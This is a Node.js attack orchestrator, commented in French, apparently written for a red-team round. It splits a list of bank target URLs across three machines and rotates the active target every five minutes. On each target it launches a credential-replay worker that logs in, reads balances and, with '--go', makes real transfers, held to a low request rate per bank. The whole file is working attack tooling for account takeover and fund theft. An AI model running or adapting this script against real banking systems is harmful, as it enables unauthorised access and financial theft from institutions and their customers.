#!/usr/bin/env node
// Orchestrateur d'attaque — répartit les cibles entre les 3 PC et fait tourner la cible active
// toutes les 5 minutes, à 3 requêtes/minute par banque.
//
//   3 PC :   node orchestrate.mjs --pc 1   (puis --pc 2, --pc 3 sur les deux autres machines)
//   1 seul : node orchestrate.mjs --pc all
//
//   --targets <fichier>   liste "https://url  # label" (une par ligne)
//   --start <ISO>         début de la manche (défaut 2026-12-12T16:00:00+01:00)
//   --slot <minutes>      durée d'un créneau (défaut 5)
//   --go                  envoie réellement ; sans --go, dry-run (login + soldes seulement)
//
// Répartition : les cibles sont triées puis distribuées en round-robin (pc-1, pc, pc+1...).
// Avec 11 cibles : PC1 = 4, PC2 = 4, PC3 = 3. Chaque PC ne touche jamais la cible d'un autre.
// À chaque créneau, le PC attaque la cible suivante de SA liste (rotation toutes les 5 min).
// Le worker (creds-replay.js) applique lui-même le plafond de 3 requêtes/minute par banque.
import fs from 'node:fs';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const REPO = path.resolve(HERE, '..', '..');
const arg = (n, d) => {
  const i = process.argv.indexOf('--' + n);
  if (i < 0) return d;
  const v = process.argv[i + 1];
  return v && !v.startsWith('--') ? v : true;
};
const PC = String(arg('pc', '1'));
const FILE = path.resolve(String(arg('targets', path.join(HERE, 'targets-red.txt'))));
const START = new Date(String(arg('start', '2026-12-12T16:00:00+01:00')));
const SLOT_MS = Number(arg('slot', 5)) * 60 * 1000;
const GO = Boolean(arg('go', false));
const WORKER = path.join(REPO, 'attack-tools', 'web', 'creds-replay.js');
const LOGDIR = path.resolve(REPO, '..', 'reports', 'attack-runs');
fs.mkdirSync(LOGDIR, { recursive: true });

function targets() {
  if (!fs.existsSync(FILE)) { console.error(`no targets file at ${FILE}`); process.exit(2); }
  const out = [];
  for (const raw of fs.readFileSync(FILE, 'utf8').split('\n')) {
    const line = raw.trim();
    if (!line || line.startsWith('#')) continue;
    const url = line.split('#')[0].trim();
    if (!/^https?:\/\//i.test(url) || /PASTE-URL/i.test(url)) continue;
    const label = (line.split('#')[1] || '').trim() || new URL(url).hostname;
    out.push({ url: url.replace(/\/$/, ''), label });
  }
  return out;
}

const all = targets();
if (!all.length) { console.error('no target'); process.exit(2); }

let shard;
if (PC === 'all') shard = all;                            // un seul PC : toute la liste
else {
  const n = Number(PC);
  if (![1, 2, 3].includes(n)) { console.error('--pc must be 1, 2, 3 or all'); process.exit(2); }
  shard = all.filter((_, i) => i % 3 === n - 1);          // round-robin entre les 3 PC
}

const slot = Math.max(0, Math.floor((Date.now() - START.getTime()) / SLOT_MS));
const active = shard[slot % shard.length];
const next = shard[(slot + 1) % shard.length];
const slotEnd = START.getTime() + (slot + 1) * SLOT_MS;

console.log(`orchestrateur — pc=${PC} slot=${slot} (${new Date(START.getTime() + slot * SLOT_MS).toISOString()} → ${new Date(slotEnd).toISOString()})`);
console.log(`cibles de ce PC (${shard.length}) :`);
shard.forEach((t, i) => console.log(`  ${i === slot % shard.length ? '▶' : ' '} ${t.label}  ${t.url}`));
console.log(`cible active : ${active.label}  ${active.url}`);
console.log(`cible suivante (créneau +1) : ${next.label}`);
console.log(`mode : ${GO ? 'GO — transferts réels' : 'DRY-RUN — login + soldes, aucun transfert'}`);
console.log(`worker : ${WORKER}\n`);

function slug(t) { return t.label.replace(/[^A-Za-z0-9._-]+/g, '_').slice(0, 40); }
function runSlot(t) {
  return new Promise((resolve) => {
    const log = fs.createWriteStream(path.join(LOGDIR, `pc${PC}-slot${slot}-${slug(t)}-${GO ? 'go' : 'dry'}.log`));
    const child = spawn(process.execPath, [WORKER, t.url, ...(GO ? ['--go'] : [])], {
      cwd: REPO, env: { ...process.env, SECRETS_DIR: path.join(REPO, 'secrets') },
    });
    child.stdout.pipe(log);
    child.stderr.pipe(log);
    const timer = setTimeout(() => {
      console.log(`  [slot ${slot}] fin du créneau, arrêt du worker sur ${t.label}`);
      child.kill('SIGTERM');
    }, Math.max(1000, slotEnd - Date.now() - 500));
    child.on('close', (code) => { clearTimeout(timer); log.end(); console.log(`  [slot ${slot}] ${t.label} terminé (code ${code})`); resolve(code); });
  });
}

await runSlot(active);
console.log(`\nProchain créneau : ${next.label}. Relancer l'orchestrateur au début du créneau suivant.`);
